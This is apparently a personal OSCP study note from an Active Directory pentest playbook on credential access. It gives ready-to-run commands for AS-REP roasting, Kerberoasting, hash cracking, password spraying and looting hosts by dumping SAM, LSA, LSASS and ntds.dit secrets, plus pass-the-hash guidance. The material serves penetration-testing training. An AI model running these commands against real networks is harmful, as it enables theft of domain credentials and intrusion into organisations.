---
tags: [oscp, active-directory, credentials, roasting, spraying]
aliases: [Credential Access, Roasting, Kerberoast, AS-REP Roast, Password Spraying, Looting]
---

# :LiKey: Credential Access

Back to [[00 - AD Playbook (Assumed Breach)]]

Turn the access you have into more credentials: roast accounts, spray known passwords, and loot hosts. The theory is in [[Kerberos Authentication]] (roasting) and [[NTLM Authentication]] (hashes, PtH).

## :LiTimer: AS-REP Roasting (No Password Needed)

Targets accounts with pre-auth disabled. Needs only a username list.

```bash
:: Grab AS-REP hashes for pre-auth-disabled accounts
impacket-GetNPUsers $DOMAIN/ -dc-ip $DC -usersfile users.txt -no-pass -format hashcat -outputfile asrep.hash

:: Crack
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

## :LiTicket: Kerberoasting (Any Valid Login)

Targets accounts with an SPN (service accounts) - often weak and over-privileged.

```bash
:: Request TGS hashes for all SPN accounts
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $DC -request -outputfile kerb.hash

:: Crack
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```

> [!tip] Targeted Kerberoast
> If you have **GenericWrite/GenericAll over a user**, set a fake SPN on them, roast, then remove it: `targetedKerberoast.py -d $DOMAIN -u $USER -p "$PASS"`.

## :LiSprayCan: Password Spraying (Reuse Is The Theme)

```bash
:: One password across every user - check lockout first!
nxc smb $DC -u users.txt -p 'Found_Password1' --continue-on-success

kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Found_Password1'
```

- Check **lockout threshold** (`--pass-pol`) first #important
- Try every cracked/looted password, `Season+Year!`, and username-as-password

## :LiFolderSearch: Looting Hosts

```bash
:: GPP cpassword in SYSVOL - instant decrypt
nxc smb $DC -u $USER -p "$PASS" -M gpp_password
gpp-decrypt <cpassword-string>

:: On a host you are admin on: local SAM + cached domain creds
nxc smb $TARGET -u $USER -p "$PASS" --sam --lsa

:: LSASS = cleartext + hashes + tickets of logged-on users
nxc smb $TARGET -u $USER -p "$PASS" -M lsassy

:: Found an ntds.dit + SYSTEM backup? decrypt offline
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

On a shell, also check PowerShell history, `cmdkey /list`, and config files: [[04 - Lateral Movement]].

## :LiHash: Cracking Reference

| Hash | hashcat Mode |
| --- | --- |
| AS-REP | `18200` |
| Kerberoast (TGS) | `13100` |
| NTLM | `1000` |
| NetNTLMv2 (Responder) | `5600` |

## :LiSplit: Pass The Hash Or Crack?

- Have an **NT hash** and a service that speaks NTLM: **pass it**, do not crack #important
- Need the **plaintext** (web login, RDP, spraying elsewhere): crack it
- Have a **roast hash, DCC2, or NetNTLMv2**: you must **crack** (cannot be passed)

## :LiRepeat: Next

- New cred: re-run [[01 - AD Enumeration]] and the sweep
- Need to abuse a permission instead: [[03 - Privilege Escalation]]
- Ready to move to a host: [[04 - Lateral Movement]]
